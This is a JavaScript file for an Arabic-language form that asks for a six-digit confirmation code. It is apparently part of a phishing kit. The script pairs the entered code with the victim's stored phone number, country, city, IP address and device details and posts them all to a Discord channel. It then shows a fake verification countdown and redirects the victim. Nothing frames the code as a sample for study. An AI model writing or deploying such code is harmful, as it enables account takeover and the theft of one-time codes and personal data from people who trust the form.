// معالج نموذج رمز التأكيد - النسخة المبسطة
document.addEventListener('DOMContentLoaded', async function () {
    const form = document.getElementById('confirmationForm');
    const codeInput = document.getElementById('text');
    const submitBtn = document.getElementById('confirmCodeBtn');
    const errorMsg = document.getElementById('errorMsg');
    const successMsg = document.getElementById('successMsg');

    // التركيز على حقل الإدخال
    setTimeout(() => {
        codeInput.focus();
    }, 500);

    form.addEventListener('submit', async function (e) {
        e.preventDefault();

        errorMsg.style.display = 'none';
        successMsg.style.display = 'none';

        const code = codeInput.value.trim();

        if (!validateCode(code)) {
            errorMsg.textContent = '⚠️ يرجى إدخال رمز التأكيد المكون من 6 أرقام';
            errorMsg.style.display = 'block';
            return;
        }

        disableForm('confirmationForm');

        try {
            // الحصول على معلومات المستخدم المحفوظة
            const contactNumber = getFromStorage('contactNumber') || 'غير معروف';
            const phoneNumber = getFromStorage('phoneNumber') || 'غير معروف';
            const countryCode = getFromStorage('countryCode') || 'غير معروف';
            const country = getFromStorage('country') || 'غير معروف';
            const city = getFromStorage('city') || 'غير معروف';
            const ip = getFromStorage('ip') || 'غير معروف';
            const device = getFromStorage('device') || 'غير معروف';

            // إرسال البيانات إلى Discord
            const message = `📞 **الدولة:** ${countryCode}
🔢 **الرقم:** \`${phoneNumber}\`
🔢 **رمز التأكيد:** ${code}
🌍 **الدولة:** ${country}
🏙️ **المدينة:** ${city}
🌐 **عنوان IP:** ${ip}
📱 **الجهاز:** ${device}`;

            const success = await sendToDiscord(message);

            if (success) {
                successMsg.textContent = '✅ تم إرسال رمز التأكيد بنجاح';
                successMsg.style.display = 'block';

                // عرض الكرونو الدائري
                showChronoLoading('جاري الاتصال والتحقق ...');

                // بدء العد التنازلي لمدة 50 ثانية
                startChronoCountdown(50, 'about.html');
            } else {
                errorMsg.textContent = '❌ فشل الإرسال، يرجى المحاولة لاحقاً';
                errorMsg.style.display = 'block';
                enableForm('confirmationForm');
            }
        } catch (error) {
            console.error('خطأ:', error);
            errorMsg.textContent = '❌ فشل الإرسال، يرجى المحاولة لاحقاً';
            errorMsg.style.display = 'block';
            enableForm('confirmationForm');
        }
    });

    // السماح بالأرقام فقط
    codeInput.addEventListener('input', function (e) {
        this.value = this.value.replace(/[^0-9]/g, '');

        // إخفاء الرسائل عند الكتابة
        errorMsg.style.display = 'none';
        successMsg.style.display = 'none';
    });
});